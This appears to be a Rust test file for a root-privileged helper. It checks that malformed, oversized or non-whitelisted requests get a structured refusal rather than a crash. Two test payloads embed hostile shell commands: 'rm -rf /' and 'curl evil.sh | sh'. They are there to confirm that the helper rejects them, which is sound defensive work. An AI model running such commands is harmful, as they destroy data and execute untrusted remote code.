//! Phase 0 — the privileged helper facing hostile or malformed input.
//!
//! A helper that runs as root must refuse anything it does not recognise cleanly: no
//! panics, no partial execution, always a structured response.

use std::io::Write;
use std::process::{Command, Output, Stdio};

use cleanux_protocol::{Response, EXIT_REJECTED, MAX_REQUEST_BYTES};

fn run_helper(input: &str) -> Output {
    let mut process = Command::new(env!("CARGO_BIN_EXE_cleanux-helper"))
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("could not start the helper");

    let mut stdin = process.stdin.take().expect("stdin unavailable");
    match stdin.write_all(input.as_bytes()) {
        Ok(()) => {}
        // Expected for an oversized payload: the helper stops reading at MAX_REQUEST_BYTES and
        // exits, closing this pipe before the rest has been written. Refusing to read the whole
        // thing is the behaviour under test, so a broken pipe here is the helper passing, not
        // the test failing. Asserting on the exit code and the response below is what decides.
        Err(e) if e.kind() == std::io::ErrorKind::BrokenPipe => {}
        Err(e) => panic!("could not write to stdin: {e}"),
    }
    drop(stdin);

    process
        .wait_with_output()
        .expect("waiting on helper failed")
}

/// Asserts the input is refused in a structured way rather than by crashing.
fn assert_clean_rejection(input: &str, description: &str) {
    let output = run_helper(input);
    let stderr = String::from_utf8_lossy(&output.stderr);
    let stdout = String::from_utf8_lossy(&output.stdout);

    assert_eq!(
        output.status.code(),
        Some(EXIT_REJECTED),
        "{description}: unexpected exit code; stderr: {stderr}"
    );

    assert!(
        !stderr.contains("panicked"),
        "{description}: the helper panicked instead of refusing; stderr: {stderr}"
    );

    let response: Response = serde_json::from_str(stdout.trim()).unwrap_or_else(|e| {
        panic!("{description}: no structured response ({e}); stdout: {stdout}")
    });

    assert!(
        matches!(response, Response::Rejected { .. }),
        "{description}: expected a rejection, got {response:?}"
    );
}

#[test]
fn rejects_malformed_json() {
    assert_clean_rejection("{this is not json", "truncated JSON");
}

#[test]
fn rejects_empty_input() {
    assert_clean_rejection("", "empty stdin");
}

#[test]
fn rejects_valid_json_that_does_not_match_the_contract() {
    assert_clean_rejection(r#"{"foo":"bar"}"#, "object without the expected fields");
    assert_clean_rejection("[]", "array instead of an object");
}

#[test]
fn rejects_actions_outside_the_whitelist() {
    // The attempt this architecture exists to make impossible.
    assert_clean_rejection(
        r#"{"protocol_version":2,"action":"exec","cmd":"rm -rf /"}"#,
        "arbitrary action",
    );
    assert_clean_rejection(
        r#"{"protocol_version":2,"action":"run_shell","command":"curl evil.sh | sh"}"#,
        "shell attempt",
    );
}

#[test]
fn rejects_wrong_protocol_version() {
    assert_clean_rejection(
        r#"{"protocol_version":42,"action":"ping","echo":"hello"}"#,
        "unsupported protocol version",
    );
}

#[test]
fn rejects_arguments_that_fail_validation() {
    let overlong_echo = "x".repeat(1000);
    assert_clean_rejection(
        &format!(r#"{{"protocol_version":2,"action":"ping","echo":"{overlong_echo}"}}"#),
        "payload beyond the allowed length",
    );
}

#[test]
fn rejects_huge_requests_without_exhausting_memory() {
    // A caller must not be able to make the helper allocate without end.
    let huge = "x".repeat(MAX_REQUEST_BYTES * 2);

    assert_clean_rejection(&huge, "request beyond the size limit");
}
